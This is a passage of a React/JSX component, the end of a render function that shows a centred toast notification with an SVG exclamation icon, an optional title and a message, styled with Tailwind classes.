            className="fixed left-1/2 top-[48%] -translate-x-1/2 -translate-y-1/2 z-50 w-[62%] max-w-[272px] rounded-[10px] bg-black/68 px-5 py-5 text-white flex flex-col items-center text-center pointer-events-none"
          >
            <svg
              viewBox="0 0 12 32"
              fill="none"
              className="w-[8px] h-[22px] mb-2.5 shrink-0"
              aria-hidden="true"
            >
              <rect x="4" y="1" width="4" height="19" rx="1.5" fill="white" />
              <circle cx="6" cy="27.5" r="2.3" fill="white" />
            </svg>

            {toast.title && (
              <p className="text-[15px] leading-[1.38] font-normal tracking-[0.01em]">
                {toast.title}
              </p>
            )}
            <p className="text-[15px] leading-[1.38] font-normal tracking-[0.01em]">
              {toast.message}
            </p>
          </div>
        )}
      </div>
    </div>
  );
}
